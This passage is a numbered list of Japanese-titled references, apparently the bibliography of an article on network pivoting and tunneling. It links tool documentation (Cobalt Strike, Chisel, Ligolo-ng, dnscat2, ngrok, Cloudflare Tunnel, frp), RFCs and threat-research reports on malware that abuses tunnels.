- [12] [Metasploit autorouteモジュールのドキュメント](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike：SOCKSプロキシ](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike：リバースポートフォワード](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel の README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ngクイックスタート](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ngリスナー](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ngローカルホスト](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socatマニュアル](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plinkマニュアル](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTYコマンドラインオプション](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxyコマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifierドキュメント](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifierのプロキシ化ルール](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7マニュアル](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng README](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035：ドメイン名—実装と仕様](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng README](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrokエージェントCLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok Web検査インターフェース](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok仮想ホスト](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok エージェント設定 v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnelの概要](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnelのオリジンパラメーター](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnelのセットアップ](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnelの構成ファイル](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnelの実行パラメーター](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frpの概念](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSHトンネルゲートウェイ](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMUネットワーキングのドキュメント](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScaleソースリポジトリ](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale：BOF-PEから構築するCDNフロント型Tailnet](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLIコマンド](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT：GhostContainerとトンネリング](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linuxバックドアが公開STUNインフラストラクチャを悪用](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT越えセッションユーティリティ（STUN）](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - ユニキャストUDPのNAT動作要件](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - KothamineマルウェアがTailscaleのtailcatを利用してネットワーク検知を回避](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasilの構成：ピアへの接続](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil FAQ：匿名性とピアリング](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research：Yggdrasil対応バックドアMythicRatatoskr](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - 光るものすべてが金とは限らない](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
